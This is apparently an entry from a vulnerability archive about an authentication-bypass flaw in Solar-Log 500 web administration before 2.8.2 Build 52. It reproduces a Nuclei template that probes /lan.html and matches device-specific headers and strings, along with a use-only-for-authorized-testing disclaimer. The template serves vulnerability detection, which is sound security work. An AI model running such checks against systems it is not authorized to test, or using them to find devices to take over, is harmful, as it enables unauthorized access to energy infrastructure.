---
title: 'solar-log-authbypass: Solar-Log 500 2.8.2 - Incorrect Access Control'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Solar Log
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/solar-log-authbypass.yaml
biupoc_url: https://poc.biu.life/ti/IRn1dgmQmkHKl4Oy6yW-eXCqYPO5EAiyqc2kJxFqeVTfHKve0DwTFELm888ZxU9RmbTm1hMFtCJyBk5r2l7DSlvKLSoMI0fQj5aH6MQZhtGvzBQWK1b5DSU
references:
- https://www.exploit-db.com/exploits/49986
- https://github.com/ping-0day/templates/blob/main/solar-log-500.yaml
- https://s4e.io/tools/solar-log-500-unauthorized-admin-access
- https://www.exploit-db.com/exploits/49987
- https://app.opencve.io/cve/?weakness=CWE-306&page=82
---

# solar-log-authbypass: Solar-Log 500 2.8.2 - Incorrect Access Control

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IRn1dgmQmkHKl4Oy6yW-eXCqYPO5EAiyqc2kJxFqeVTfHKve0DwTFELm888ZxU9RmbTm1hMFtCJyBk5r2l7DSlvKLSoMI0fQj5aH6MQZhtGvzBQWK1b5DSU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Solar Log
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Solar-Log 500 2.8.2 is susceptible to incorrect access control because the web administration server for Solar-Log 500 all versions prior to 2.8.2 Build 52 does not require authentication, which allows arbitrary remote attackers gain administrative privileges by connecting to the server.

## PoC

```yaml
id: solar-log-authbypass

info:
  name: Solar-Log 500 2.8.2 - Incorrect Access Control
  author: geeknik
  severity: high
  description: Solar-Log 500 2.8.2 is susceptible to incorrect access control because the web administration server for Solar-Log 500 all versions prior to 2.8.2 Build 52 does not require authentication, which allows arbitrary remote attackers gain administrative privileges by connecting to the server.
  reference:
    - https://www.exploit-db.com/exploits/49986
  classification:
    cwe-id: CWE-284
  metadata:
    max-request: 1
  tags: solarlog,auth-bypass,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/lan.html"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - "IPC@CHIP"

      - type: word
        part: body
        words:
          - " Solare Datensysteme GmbH"
          - "mailto:info@solar-log.com"
        condition: and
# digest: 4a0a00473045022100af9d1054a8c4806680fa5d9e457b5bb90a31909898520e37fa234f85911c960702202067de1e736f53f0340062ed03752f2a00664c7f25031e014198723e5f851853:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_solar-log-authbypass-solar-log-500-2-8-2-incorrect-access-control.yaml`](../../pocs/2025/2025_solar-log-authbypass-solar-log-500-2-8-2-incorrect-access-control.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/solar-log-authbypass.yaml
- https://www.exploit-db.com/exploits/49986
- https://github.com/ping-0day/templates/blob/main/solar-log-500.yaml
- https://s4e.io/tools/solar-log-500-unauthorized-admin-access
- https://www.exploit-db.com/exploits/49987
- https://app.opencve.io/cve/?weakness=CWE-306&page=82
